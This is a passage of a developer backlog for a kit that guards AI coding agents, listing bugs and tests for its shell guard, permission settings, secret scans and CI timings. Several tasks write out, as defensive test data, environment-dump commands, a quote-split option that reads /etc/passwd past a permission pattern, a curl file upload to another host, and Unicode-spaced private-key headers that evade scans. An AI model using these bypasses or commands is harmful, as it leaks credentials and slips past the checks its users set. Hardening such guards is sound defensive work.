- **Paths:** kit/.uak/bin/guard#new:guard_rule_environment_dump, kit/.uak/docs/WHY.md#new:row:UAK-377, kit/.uak/tests/test_guard_environment_dump.py, kit/.uak/tests/timings/test_guard_environment_dump.txt
- **Reads:** kit/.uak/bin/guard#check_bash,#shell_words, kit/AGENTS.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1, `guard bash claude`; follow-up I15, review of UAK-254): allowed: `env`, `printenv`, `set`, `export -p`, `cat /proc/self/environ`. A key exported in the agent's shell reaches the transcript in one line; kit/AGENTS.md §1.5 says secrets are never printed, after: refused, with the way out (`[ -n "${NAME:-}" ] && echo set` tells whether a variable exists without its value): `env` and `printenv` with no operand (alone, in a pipe, redirected); `printenv NAME` and `echo $NAME` where NAME holds KEY, TOKEN, SECRET, PASSWORD or PASSWD (any case); `export -p`, `declare -p`, `declare -x`, `typeset -x`, `set` and `compgen -v` with no name; any reader of `/proc/*/environ`, what passes: `env NAME=1 cmd`, `env -i cmd`, `env -u NAME cmd`, `printenv HOME`, `export NAME=1`, `set -e`, `set -o pipefail`, `declare -x NAME=1`, a message that mentions these words, both readings of the guard; the row `UAK-377` of WHY.md cites follow-up 15
- **Tests:** environment_dumps_are_refused, a_secret_named_variable_is_refused, env_that_runs_a_command_passes, checking_that_a_variable_is_set_passes
- **Verify:** `python3 kit/.uak/tests/test_guard_environment_dump.py`
- **Next step:** a new function after `check_bash`, read through `gr_words` (UAK-375)

## UAK-378 · The guard asks for an option the settings ask for when it is written so their pattern cannot see it

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-375
- **Paths:** kit/.uak/bin/guard#new:guard_rule_asked_options, kit/.uak/docs/WHY.md#new:row:UAK-378, kit/.uak/tests/test_guard_asked_options.py, kit/.uak/tests/timings/test_guard_asked_options.txt
- **Reads:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/bin/guard#shell_words
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-up 24, review of UAK-254): the settings allow `Bash(git blame:*)`, `Bash(git rev-list:*)` and `Bash(rg:*)` and ask `Bash(git blame *--con*)`, `Bash(git rev-list *--ou*)`, `Bash(rg *--pre*)`: patterns on the text as typed. `git blame --c""ontents=/etc/passwd README.md` and `git rev-list --o""utput=x HEAD` hold no `--con` or `--ou` as text, and the guard allows them (`guard bash claude`); whether Claude Code joins quotes before it matches is not in its documentation (unverified). `rg --hostname-bin ./x foo` (rg runs the program to find the host name) is allowed by `Bash(rg:*)` and asked by nothing, after: `guard_rule_asked_options` asks, with the option's name, when the words (`gr_words`) hold an option of the settings' ask list for its command and the raw text does not hold it as typed (a quote, a backslash or `$'…'` inside the option word): `--output` of git log, show, diff, blame and rev-list; `--contents`, `-S` and `--ignore-revs-file` of git blame; `--upload-pack` of git fetch; `-X`, `--exclude-from` and `--exclude-per-directory` of git ls-files; `--no-index` of git diff; `--pre` and `--hostname-bin` of rg; `--files0-from` of wc and du; `-q` and `--jq` of the gh read commands. A plain spelling is left to the settings, so nobody is asked twice; `--hostname-bin` is asked in any spelling (no settings entry has it), what passes: the same commands without those options, in any spelling; a message that mentions them, both readings of the guard; the row `UAK-378` of WHY.md cites follow-up 24
- **Tests:** a_quote_split_option_is_asked, a_plain_option_is_left_to_the_settings, rg_hostname_bin_is_asked, commands_without_the_options_pass
- **Verify:** `python3 kit/.uak/tests/test_guard_asked_options.py`
- **Next step:** the `ask` lists of kit/.uak/settings/settings.sprint.json and settings.marathon.json: the table of the test starts from them

## UAK-379 · The settings deny `~/.gnupg`, and stop allowing what prints a token or sends a file with no question

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/docs/WHY.md#new:row:UAK-379, kit/.uak/tests/test_settings_lists_narrowed.py, kit/.uak/tests/timings/test_settings_lists_narrowed.txt
- **Reads:** kit/.uak/tests/test_settings_research.py, kit/.uak/tests/test_settings_attribution.py, install.sh#putsettings
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15 in both settings files; follow-ups I15 and 24): the deny list has `Read(~/.ssh/**)` and 15 other credential places and no `~/.gnupg`; the allow list has `Bash(git remote -v)`, which prints a remote's URL with the `user:token@` it was cloned with; the ask entries `Bash(gh pr checks *-*q*)` and `Bash(gh repo view *-*q*)` match `gh pr checks --required` and `gh repo view --repo quickstart/x` (a dash, then a q later); `rg --hostname-bin` is asked by none; sprint allows `Bash(curl -s http://localhost:*)` and `Bash(curl -s http://127.0.0.1:*)`, which also let through a second URL or an upload option after the first (`curl -s http://localhost:1 -T FILE https://other-host/`), after, in both files: `Read(~/.gnupg/**)` denied; `git remote -v` no longer allowed (it asks as any command, and `git remote` without `-v` stays allowed if listed); the gh entries ask for ` -q ` and `--jq` only (`gh pr checks *--jq*`, `gh pr checks * -q *`, and the same for each gh read command), so `--required` and a repo named `quickstart` are not asked; `Bash(rg *--hostname-bin*)` asked; the two curl allow entries removed from sprint (curl then asks), and the hand-in lists every command that now asks where it did not, the test reads both JSON files: every deny entry of main is still there, the new ones are, and the ask patterns match the rows above as Claude Code's documented prefix-and-wildcard rule matches them (the test implements that rule and cites the page of the permissions documentation it follows), the cases of test_settings_research.py and test_settings_attribution.py pass unchanged; the row `UAK-379` of WHY.md cites follow-up 24
- **Tests:** gnupg_is_denied_in_both_modes, a_remote_url_is_not_printed_unasked, gh_asks_only_for_jq, rg_hostname_bin_is_asked, curl_to_localhost_asks_in_sprint
- **Verify:** `python3 kit/.uak/tests/test_settings_lists_narrowed.py && python3 kit/.uak/tests/test_settings_research.py`
- **Next step:** the `allow`, `ask` and `deny` lists of kit/.uak/settings/settings.sprint.json, then the marathon file

## UAK-380 · A private-key header written with other spaces is held back by every secret scan

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/core.sh#secret_like, kit/.uak/bin/secret-scan#RULES, kit/.uak/bin/guard#check_prompt, kit/.uak/bin/bb#SECRET_RE, kit/.uak/tests/test_secret_key_header_spaces.py, kit/.uak/tests/timings/test_secret_key_header_spaces.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh#TRAILERS_AWK, kit/.uak/tests/test_secret_lists_agree.py, kit/.uak/tests/test_prompt_secret_table.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-up 52, review r5 of UAK-276): the header of an RSA private key (five dashes, `BEGIN`, `RSA PRIVATE KEY`, five dashes) with each space written as U+00A0 passes `secret_like` (`printf … | secret_like` printed nothing, exit 1) and the `SEC_PRIVATE_KEY` pattern of secret-scan (`grep -E` with it: exit 1). All four scans need a literal space: `secret_like` and `check_prompt` look for five dashes and `BEGIN ` and `PRIVATE KEY`, RULES for five dashes and `BEGIN ([A-Z0-9 ]+ )?PRIVATE KEY`, and bb's `SECRET_RE` for `PRIVATE KEY`. The review saw it pass all three scans of a landing and every claims write, after: a private-key header whose words are separated by a tab, two or more spaces, or any of the Unicode spaces trailers.sh's `nz` maps (U+00A0, U+2000 to U+200A, U+202F, U+205F, U+3000), or with U+200B to U+200D or U+2060 between them, is a private key for `secret_like`, secret-scan, `check_prompt` and `SECRET_RE`; the reason names it as a private key, as today, one table: each spelling goes through the four scans, and all four hold it back; every row of test_secret_lists_agree.py and test_prompt_secret_table.py answers as on main (no key-shaped literal in the test file: each is built from its parts)
- **Tests:** a_key_header_with_other_spaces_is_held_back_everywhere, the_four_scans_agree_on_the_header_table, what_passed_still_passes
- **Verify:** `python3 kit/.uak/tests/test_secret_key_header_spaces.py && python3 kit/.uak/tests/test_secret_lists_agree.py`
- **Next step:** the five dashes and `BEGIN ` line of `secret_like` in kit/.uak/bin/lib/core.sh, then the private-key lines of `check_prompt` (guard line ~2809)

## UAK-381 · The AI-line check reads an emoji before the tool, a continued trailer, a second co-author on one line and a tag's message

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/trailers.sh#TRAILERS_AWK,#trailers_pre_push, kit/.uak/tests/test_trailers_more_shapes.py, kit/.uak/tests/timings/test_trailers_more_shapes.txt
- **Reads:** kit/.githooks/pre-push, kit/.githooks/commit-msg, kit/.uak/tests/test_commit_msg_trailers.py, kit/.uak/tests/test_guard_ai_trailer.py, kit/.uak/tests/test_ci_ai_trailer.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1: `. kit/.uak/bin/lib/trailers.sh`, then `trailers_scan_text` on a message whose third line is the shape; follow-ups 32 and 47): exit 0 (passes) for `Generated with 🤖 Claude Code`; for `Co-Authored-By:` with ` Claude <noreply@anthropic.com>` on the next line (git reads a trailer continued by a line that starts with a space); for `Co-authored-by: Ana <ana@x.org>, Co-authored-by: Claude <noreply@anthropic.com>`. Exit 1 (refused) for `Co-authored-by: Bernard <claude.bernard@anthropic.com>`, and for the sentence `Generated with Claude Code and then reviewed by me`, though the guard's own refusal says "a sentence that mentions a tool passes". `trailers_pre_push` reads the commit a pushed tag names (`$lsha^{commit}`), never an annotated tag's own message, after: the three first shapes are refused by `trailers_scan_text`, so by the guard, commit-msg, pre-push and CI alike; the two last pass (an address at a tool's domain counts when its name or its local part names a tool or is `noreply`; after "Generated with TOOL", words that are not a link, a version or punctuation make a sentence); a pushed annotated tag whose message holds such a line is refused by pre-push with the tag's name and the way out (`git tag -f -a NAME -m …`, a local move, then push again), what must not change: every case of test_commit_msg_trailers.py, test_guard_ai_trailer.py and test_ci_ai_trailer.py, not here: the guard's reading of `git tag -m` and git notes (follow-up 86, the other half of this plan)
- **Tests:** an_emoji_before_the_tool_is_read, a_continued_trailer_is_read, a_second_coauthor_on_one_line_is_read, a_person_at_a_tool_domain_passes, a_sentence_after_generated_passes, an_annotated_tag_message_is_read
- **Verify:** `python3 kit/.uak/tests/test_trailers_more_shapes.py && python3 kit/.uak/tests/test_commit_msg_trailers.py`
- **Next step:** `ai_line`, `generated` and `identity` inside `TRAILERS_AWK`; the `refs/tags/*` lines of `trailers_pre_push`

## UAK-382 · test_region_claims bounds what means a wrong span, not counts that grow with every task

- **Type:** test
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_region_claims.py, kit/.uak/tests/timings/test_region_claims.txt
- **Reads:** kit/.uak/bin/lib/regions.py
- **Test-First:** no (no behaviour of the kit changes; the hand-in shows the new check red on a copy of regions.py that makes every Python span one line too long)
- **Acceptance:** what was seen (`git log -- kit/.uak/tests/test_region_claims.py`, 2026-12-15; follow-up 35): `MEASURED` was measured again by hand five times since 2026-12-04, three of them because main was red: 61ad37c97 (2026-12-04), ecdc5f8d1 (2026-12-05, "216 names not the first, bound 214") and 0349420e1 (2026-12-10, "245 names not the first, bound 242"). The bound of each kind of refusal is the measured count plus 10 % and 5 (`the_regions_of_the_kits_own_files_never_cross`), and the counts of "twice" (554) and "not the first name" (245) rise with the kit's code. Also: the file took 299 s on Windows in job 146142802213 (run 47668768182), its entry says `windows 257`, after: no count of the kit's own files is compared with a number measured by hand. Each name refused as "twice" or "not the first name" is checked one by one against the reading the test already makes without the code under test (Python's `ast`; for shell and JavaScript the statement's own text): the name is given a value more than once, or is not the first name of its statement; one that is not fails with its file and line. "also a function", "end not certain" and "crosses a region" keep fixed bounds that do not grow with the kit (1, 0, 0), proved in the test: a copy of a kit file with 100 more constants of each refused kind keeps the test green; a copy of regions.py that makes every Python span one line too long makes it red, the Windows time fits its entry and stays under 300 s (the hand-in shows a Windows run of the branch); moving and editing lines of an existing case needs the human's allow of the tests (read `uak allow UAK-382 --tests`), which the hand-in asks for
- **Tests:** growing_kit_files_need_no_new_bound, a_wrong_span_everywhere_is_still_red, each_refusal_is_checked_by_the_other_reading
- **Verify:** `python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** `MEASURED` and the bound loop at the end of `the_regions_of_the_kits_own_files_never_cross`

## UAK-383 · test_gate_scope counts only the processes the scope check starts

- **Type:** test
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_gate_scope.py, kit/.uak/tests/timings/test_gate_scope.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_gate_scope
- **Test-First:** no (a flaky case of a test; no behaviour of the kit changes)
- **Acceptance:** what was seen (follow-up 51): `scope_check_is_one_pass_for_200_files` failed with 18 and 19 processes on ubuntu in run 47407497396, on a branch that did not touch it; the case wants exactly the same count for 200 files as for 20 (`expect(n200 == n20, …)`, test_gate_scope.py line 160). And the file took 30 s on Windows in job 146315627327 (2026-12-07), its entry says `windows 12`, after: the cause is named in the hand-in (which process differs between the two counts; on a failure the case prints the names of both runs' processes); only the programs the scope check itself runs are counted, so a process git or the system starts by itself (an automatic gc, a credential helper) cannot change the count; 200 files and 20 files still start the same programs, and the bound `LIMIT_ACCEPT` is unchanged, proof: the file passes 20 times in a row on Linux on the author's machine (the hand-in shows the loop and its count) and on the Windows job; the timing file carries the measured values; editing the existing line needs the human's allow of the tests (read `uak allow UAK-383 --tests`)
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_gate_scope.py`
- **Next step:** `scope(…, count=True)` in kit/.uak/tests/test_gate_scope.py: how the processes are counted

## UAK-384 · test_update_local_patches runs under the 300 s of a re-run on Windows

- **Type:** test
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_update_local_patches.py, kit/.uak/tests/timings/test_update_local_patches.txt, kit/.uak/tests/test_update_local_patches_more.py, kit/.uak/tests/timings/test_update_local_patches_more.txt
- **Reads:** install.sh#local_patches, scripts/ci_timings.py, scripts/ci_select.py
- **Test-First:** no (the cases move; none changes)
- **Acceptance:** what was seen: the file took 641 s on Windows in job 146315627380 (2026-12-07); its entry says `windows 643` (measured 2026-12-04, run 47387403032, Windows 514 s then). A file whose entry is over 300 s is not run a second time when it fails (AGENTS.md rule 8): one slow runner fails the job (follow-up 43), after: the cases are split between the file and test_update_local_patches_more.py (or the Windows rounds are cut with the reason said in the file), each file at most 240 s on Windows and under its `ci` entry on Linux and macOS, measured on CI and written with `scripts/ci_timings.py --write`; every case and every assertion is kept, moved whole (the hand-in asks the human's allow of the tests: read `uak allow UAK-384 --tests`)
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_update_local_patches.py && python3 kit/.uak/tests/test_update_local_patches_more.py`
- **Next step:** the case list at the end of kit/.uak/tests/test_update_local_patches.py and the per-case times of job 146315627380

## UAK-385 · test_land fits the 300 s of a re-run on macOS

- **Type:** test
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_land.py, kit/.uak/tests/timings/test_land.txt, kit/.uak/tests/test_land_table.py, kit/.uak/tests/timings/test_land_table.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#land_run, scripts/ci_timings.py
- **Test-First:** no (the cases move; none changes)
- **Acceptance:** what was seen: test_land's entry says `ci 421` (measured 2026-12-04, run 47409347410), so on macOS a failure is never run again; the review of UAK-276 measured 336 s on macOS and job 146142801830 (run 47668768182) 277 s (follow-up 52: "split the generated table"), after: the generated table moves to test_land_table.py; each file's `ci` and `windows` entries are at most 240, measured on CI (a `ci-full` run of the branch for macOS) and written with `scripts/ci_timings.py --write`; every case and assertion kept, moved whole (the human's allow of the tests: read `uak allow UAK-385 --tests`)
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_land.py && python3 kit/.uak/tests/test_land_table.py`
- **Next step:** the generated table in kit/.uak/tests/test_land.py (round 5 of UAK-276)

## UAK-386 · Four timing files say what CI measured

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/timings/test_settings_research.txt, kit/.uak/tests/timings/test_lint_large_backlog.txt, kit/.uak/tests/timings/test_smoke_leftover_kit_test.txt, kit/.uak/tests/timings/test_integrate_outside_truth.txt
- **Reads:** scripts/ci_timings.py
- **Test-First:** no (numbers only)
- **Acceptance:** what was seen (job logs of 2026-12-06 and 07; follow-ups 22 and 46): test_settings_research 23 s on Windows (entry 17, job 146142802123) and 9 s on macOS (ci 6); test_lint_large_backlog 40 s on macOS (ci 35, job 146142801852); test_smoke_leftover_kit_test 76 s on macOS (ci 60, job 146315626942); test_integrate_outside_truth 224 s on Windows (entry 172, job 146142802118), after: the four files are written by `python3 scripts/ci_timings.py --runs 10 --write …` from green runs of main, each with its `# measured DATE RUN` line; no entry of another file changes
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_ci_timings.py`
- **Next step:** `python3 scripts/ci_timings.py --runs 10` (prints the table, writes nothing)

## UAK-387 · What `uak` echoes of an ID or a `.uak-env` line is cleaned, and `review --help` lists the causes

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/uak#new:block:uak-env,#new:block:command-help, kit/.uak/bin/lib/core.sh#bad_id, kit/.uak/tests/test_dispatcher_echo_clean.py, kit/.uak/tests/timings/test_dispatcher_echo_clean.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/memory.sh#REJECT_CAUSES, kit/.uak/tests/test_v511.py, kit/.uak/tests/test_unknown_command_hints.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-ups 27, 29 and 41): in a throwaway Git folder, `bash kit/.uak/bin/uak` with the word `zz`, ESC `[31mRED`, a CR and `OK fake` printed `ERROR: Unknown command: zz`, then the ESC, the CR and `OK fake` as they came (`od -c`), from line 123 of kit/.uak/bin/uak; `bad_id` (core.sh) prints `'$1'` as typed; the `.uak-env` reader skips a `UAK_AGENT` value with a character outside `A-Za-z0-9_.-` with `continue` and no word (bin/uak line 46), so the identity silently stays the shell's; the help of review (read `uak review --help`) prints the usage line with `--cause CAUSE` and not the eight causes of `REJECT_CAUSES`, so a reviewer probes with a write to learn them, after: the ID of `bad_id` is shown through `uak_clean`, cut at 40 characters with the cut said; the first words and `UAK_CODE` stay; a skipped `.uak-env` line prints once on stderr which key it skipped and why (no value shown); the help of review prints a second line `--cause: one of …` read from `REJECT_CAUSES`, kit/.uak/bin/uak stays within the 330 lines test_v511.py holds; every case of test_unknown_command_hints.py passes unchanged, the `Unknown command` line of the run above (follow-up 71 too) is UAK-418's, in its block `unknown-command`
- **Tests:** a_bad_id_is_shown_cleaned, a_skipped_uak_env_line_is_said, review_help_lists_the_causes
- **Verify:** `python3 kit/.uak/tests/test_dispatcher_echo_clean.py && python3 kit/.uak/tests/test_v511.py`
- **Next step:** the `.uak-env` loop at the top of kit/.uak/bin/uak (into the new block `uak-env`), then the `uak CMD --help` loop after `usage` (into the new block `command-help`); `bad_id` in lib/core.sh

## UAK-388 · The push refusal and the pre-commit test count a task whose title holds `<`

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-356 (kit/.githooks/pre-commit has no region, and the three tasks change the same `if` of it: they go shortest first)
- **Paths:** kit/.uak/bin/guard#push_base_msg, kit/.githooks/pre-commit, kit/.uak/tests/test_first_task_titles.py, kit/.uak/tests/timings/test_first_task_titles.txt
- **Reads:** kit/.uak/templates/TASKS.template.md, kit/.uak/bin/lib/core.sh#valid_id, kit/.uak/tests/test_guard_setup_push.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-up 30, review of UAK-265): with a backlog (read `.uak/TASKS.md`) holding `## UAK-001 · Support <video> tags`, `git push origin main` is refused with "This project has no task yet … a person pushes to main"; with the title `Support video tags` it is refused with "Push your feat/ branch" and the gate's way. Both `push_base_msg` and pre-commit (line 14) count a heading only when it holds no `<` anywhere, after: a heading `## ID · TITLE` with an ID `valid_id` takes is a task unless its whole title is one placeholder `<…>`, as TASKS.template.md writes it (`## HACK-001 · <one visible result>`); the guard and pre-commit read it by one pattern, and the test runs both on one table, what must not change: every case of test_guard_setup_push.py
- **Tests:** a_title_with_angle_brackets_is_a_task, the_template_heading_is_no_task, guard_and_pre_commit_agree
- **Verify:** `python3 kit/.uak/tests/test_first_task_titles.py && python3 kit/.uak/tests/test_guard_setup_push.py`
- **Next step:** the `grep -E '^## [A-Z][A-Z0-9]*-[0-9]{3,} '` line of `push_base_msg` and line 14 of kit/.githooks/pre-commit

## UAK-389 · The clock reads a zone at UTC+0 from the zone data, and refuses what is no zone

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/clock, kit/.uak/tests/test_clock_zero_offset.py, kit/.uak/tests/timings/test_clock_zero_offset.txt
- **Reads:** kit/.uak/tests/test_clock_zone.py, kit/.uak/tests/test_setup_zone_posix.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, `bash kit/.uak/bin/clock --check ZONE` on a Linux machine with /usr/share/zoneinfo; follow-up 38, review of UAK-296): `Iceland` is refused ("cannot be resolved on this computer"), though /usr/share/zoneinfo/Iceland exists and Python's zoneinfo reads it; `Africa/Abidjan` says "read through Python's zoneinfo: this computer's date has no zone data", though its file exists and `TZ=Africa/Abidjan date` prints GMT; `posixrules` and `localtime` are accepted as zones; `Japan` is accepted. The cause read in the code: `named_resolves` takes a file only when `date` gives an offset other than 0 on 1 January or 1 July, after: a zone whose file exists and whose offset is 0 all year resolves through the data when `date` reads that file (the check tells a file read from a name `date` ignored, e.g. by the abbreviation it prints); `posixrules`, `localtime`, `Factory` and names under `posix/` or `right/` are refused with the clock's sentence; each line says truly where the zone was read, the refusal sentence and the epochs of every zone of test_clock_zone.py and test_setup_zone_posix.py are as on main
- **Tests:** a_zone_at_utc_is_read_from_the_data, a_single_word_zone_in_the_data_resolves, posixrules_and_localtime_are_refused, the_line_says_where_it_was_read
- **Verify:** `python3 kit/.uak/tests/test_clock_zero_offset.py && python3 kit/.uak/tests/test_clock_zone.py`
- **Next step:** `named_resolves` and `zone_file` in kit/.uak/bin/clock

## UAK-390 · The intake takes the zones the form takes, and the clock's refusal is in Spanish on the Spanish page

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-330
- **Paths:** kit/.uak/bin/lib/planning.py#INTAKE_ZONE, kit/.uak/bin/lib/workspace.js, kit/.uak/tests/test_intake_zone_form.py, kit/.uak/tests/timings/test_intake_zone_form.txt
- **Reads:** kit/.uak/bin/lib/setup.py#TIME_ZONE,#real_zone, kit/.uak/bin/clock, kit/.uak/tests/test_setup_guide.py, kit/.uak/tests/test_setup_zone_posix.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-ups I6 and 21): `INTAKE_ZONE` (planning.py) is `(UTC|[A-Za-z]+(/[A-Za-z0-9_+-]+){1,2})\Z`; its `fullmatch` is None for `CST6`, `Iceland` and `Japan`, which setup.py's `TIME_ZONE` takes since UAK-296, so a pasted schedule with the zone the clock told the person to type is refused by the intake; the `NOTES` table of workspace.js has no line for the clock's refusal ("the time zone '…' cannot be resolved on this computer …", grep: no match), so the Spanish page shows it in English, after: the intake accepts exactly what the form accepts (the same pattern, then `real_zone`); `NOTES` holds the clock's refusal and its `pip install tzdata` sentence in Spanish, with the zone kept as written, what must not change: every case of test_setup_guide.py (`spanish_journey_has_no_english` included) and test_setup_zone_posix.py
- **Tests:** the_intake_takes_a_posix_zone, the_intake_takes_a_single_word_zone, the_clock_refusal_reads_in_spanish
- **Verify:** `python3 kit/.uak/tests/test_intake_zone_form.py && python3 kit/.uak/tests/test_setup_guide.py`
- **Next step:** `INTAKE_ZONE` and its one use (`type_ == "zone"`) in kit/.uak/bin/lib/planning.py; `var NOTES` in workspace.js

## UAK-391 · The UI-Widths refusal shows a cleaned, short value, and the design docs name UI-Widths

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/done.sh#ui_gate, kit/.uak/skills/product-ui/SKILL.md, kit/.uak/modes/marathon.md, kit/.uak/tests/test_ui_widths_value.py, kit/.uak/tests/timings/test_ui_widths_value.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/tests/test_ui_widths.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-up I3, review of UAK-257): `UI_WIDTHS_ERR` (done.sh line 53) puts the value of `UI-Widths` in the sentence whole and raw, so a 5,000-character value is printed whole; no case has exactly 7 widths (the bound is 6); product-ui/SKILL.md (lines 60 to 68) and modes/marathon.md (lines 43 and 45) say "1280 and 390" with no word of UI-Widths, after: the value goes through `uak_clean`, cut at 80 characters with the cut said; a case with 6 widths passes and one with 7 is refused; the widths in the sentence read "200, 300 and 400", not "200 and 300 and 400"; both documents say "the widths of UI-Widths in .uak/PROJECT.md (by default 1280 and 390)", every case of test_ui_widths.py passes unchanged
- **Tests:** a_long_value_is_cut_and_cleaned, seven_widths_are_refused, the_widths_read_as_a_list, the_docs_name_ui_widths
- **Verify:** `python3 kit/.uak/tests/test_ui_widths_value.py && python3 kit/.uak/tests/test_ui_widths.py`
- **Next step:** the `UI_WIDTHS_ERR=` line and the `shotwords=` line of `ui_gate` in kit/.uak/bin/lib/done.sh

## UAK-392 · An intercepted TLS connection, a captive portal and a cut SSH handshake are said to be the network

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/net.sh#net_unreachable_hint, kit/.uak/tests/test_net_tls_portal.py, kit/.uak/tests/timings/test_net_tls_portal.txt
- **Reads:** kit/.uak/tests/test_v57_tools.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-up 48, review of UAK-271): the pattern of the network class (net.sh line 63) has no words for `SSL certificate problem`, `server certificate verification failed`, `kex_exchange_identification` or `Connection closed by … port 22`, so these git errors of a venue network get no hint; no case has git answering in another language, after: these are the network class, and the hint says the network may intercept connections (a captive portal or a proxy) and what to try (open a web page to accept the portal, another network); a stand-in git that writes its errors in Spanish shows what the kit does (the hand-in says whether it runs git in the C locale or reads the Spanish words); the hints of the wordings of main are unchanged
- **Tests:** tls_interception_is_the_network, a_cut_ssh_handshake_is_the_network, git_in_another_language_is_read
- **Verify:** `python3 kit/.uak/tests/test_net_tls_portal.py`
- **Next step:** the first `grep -Eqi` of `net_unreachable_hint`

## UAK-393 · The machine notes of `uak next` skip `none` inside a chain and never wait on a planted pipe

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/status.sh#machine_notes, kit/.uak/tests/test_machine_notes_edges.py, kit/.uak/tests/timings/test_machine_notes_edges.txt
- **Reads:** kit/.uak/tests/test_next_machine_notes.py, kit/.uak/tests/test_next_kit_check_bounded.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-ups I2 and 44, reviews of UAK-258 and UAK-314): `none`, `manual`, `n/a` and `-` count as no tool only as the whole Verify (CLI.md, row `next`); in `none && python3 x` the part `none` is looked up as a command and named missing (`machine_notes`, the parts loop); the claim file `uak-kit-latest.ask` is made with `set -C` (lines 766 and 777), which refuses an existing regular file only: a FIFO at that path blocks the open; no case fails when `set -C` is removed, after: those four words are no tool as the first word of any part; the claim is not opened when the path exists and is not a regular file (said once, `next` goes on in under 2 s with no network ask); a case with two writers at once fails on a copy without `set -C`, every case of test_next_machine_notes.py and test_next_kit_check_bounded.py passes unchanged
- **Tests:** none_inside_a_chain_is_no_tool, a_fifo_claim_never_blocks_next, two_writers_make_one_claim
- **Verify:** `python3 kit/.uak/tests/test_machine_notes_edges.py && python3 kit/.uak/tests/test_next_machine_notes.py`
- **Next step:** the parts loop of `machine_notes tools` and the `( set -C; …)` lines of `machine_notes kit`

## UAK-394 · The integrate hint lists only the commit that merged the task

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_mutate, kit/.uak/tests/test_integrate_hint_first_parent.py, kit/.uak/tests/timings/test_integrate_hint_first_parent.txt
- **Reads:** kit/.uak/tests/test_integrate_outside_truth.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-up 33, review of UAK-260): the hint "uak integrate ID --integrated COMMIT … (git log --oneline BASE -- FILE lists it after a git fetch)" (done.sh line 399) lists, for a task merged with a merge commit, every commit of the task's branch that touched the file as well as the merge, after: the hint says `git log --oneline --first-parent BASE -- FILE`, which lists the merge (and a squash) only; a case with a merge commit runs the printed command in its fixture and finds the merge first and no commit of the branch, other words of the line unchanged
- **Tests:** the_hint_lists_the_merge_only
- **Verify:** `python3 kit/.uak/tests/test_integrate_hint_first_parent.py`
- **Next step:** the `Changed again: uak integrate` printf of `integrate_mutate`

## UAK-395 · doctor says when this repository's own commit-msg hook is gone, and a pipe as settings.json never stops it

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-330
- **Paths:** kit/.uak/bin/doctor#settings_py,#new:block:own-commit-msg, kit/.uak/tests/test_doctor_own_hooks.py, kit/.uak/tests/timings/test_doctor_own_hooks.txt
- **Reads:** .githooks/commit-msg, kit/.uak/tests/test_hooks_health.py, kit/.uak/tests/test_doctor_stability.py
- **Test-First:** yes
